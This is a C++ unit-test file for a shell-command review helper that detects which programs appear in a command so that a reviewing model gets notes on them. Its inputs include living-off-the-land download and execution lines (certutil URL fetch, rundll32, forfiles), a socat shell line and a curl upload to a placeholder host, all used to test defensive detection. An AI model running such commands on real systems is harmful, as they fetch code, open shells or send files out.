// Copyright (C) 2026 Intel Corporation
// SPDX-License-Identifier: Apache-2.0
//
// The program notes command-review hands the model (src/curblane/command_notes.h): which programs of a command are
// found, and that a word that is not a program gets no note.
#include <gtest/gtest.h>

#include <string>
#include <vector>

#include "../src/curblane/command_notes.h"

using curblane::detail::ProgramNotes;

namespace {
std::vector<std::string> Names(const std::string& line) {
    std::vector<std::string> out;
    for (const auto& n : ProgramNotes(line, 8)) out.push_back(n.first);
    return out;
}
using V = std::vector<std::string>;
}  // namespace

TEST(CommandNotes, FindsProgramsInCommandPosition) {
    EXPECT_EQ(Names("less README.md"), V({"less"}));
    EXPECT_EQ(Names("cat x | awk '{print}' && gdb -batch a.out"), V({"awk", "gdb"}));
    EXPECT_EQ(Names("echo $(certutil -urlcache -f http://x/a a.exe)"), V({"certutil"}));
    EXPECT_EQ(Names("/usr/bin/less -R log"), V({"less"}));
    EXPECT_EQ(Names("C:\\Windows\\System32\\rundll32.exe x.dll,Run"), V({"rundll32"}));
}

TEST(CommandNotes, LooksPastWrappersAndAssignments) {
    EXPECT_EQ(Names("PAGER=cat sudo -u root env FOO=1 less /etc/hosts"), V({"env", "less"}));
    EXPECT_EQ(Names("timeout 5 socat - EXEC:sh"), V({"timeout", "socat"}));
    EXPECT_EQ(Names("find . -name '*.c' -exec gdb -batch {} \\;"), V({"gdb"}));
    EXPECT_EQ(Names("ls | xargs -n1 tclsh x.tcl"), V({"xargs", "tclsh"}));
}

TEST(CommandNotes, ReadsCommandTextAfterDashC) {
    EXPECT_EQ(Names("sh -c 'man ls | more'"), V({"man", "more"}));
    EXPECT_EQ(Names("cmd /c \"forfiles /p c:\\ /c calc\""), V({"forfiles"}));
}

TEST(CommandNotes, AWordThatIsNotAProgramGetsNoNote) {
    EXPECT_TRUE(Names("echo \"less is more\"").empty());
    EXPECT_TRUE(Names("git commit -m 'awk at last: less is more'").empty());
    EXPECT_TRUE(Names("grep -r time src").empty());
    EXPECT_TRUE(Names("").empty());
}

TEST(CommandNotes, CommonProgramsTheModelKnowsHaveNone) {
    // a note on git, curl or pip made the model call fewer of their dangerous uses dangerous (curblane-eval/shell, dev half)
    EXPECT_TRUE(Names("git push --force && curl -T x http://h && pip install y").empty());
}

TEST(CommandNotes, IsBounded) {
    EXPECT_EQ(ProgramNotes("less a; more b; awk 1; gdb c; ed d; nano e", 4).size(), 4u);
    EXPECT_EQ(Names("less a; less b"), V({"less"}));
}
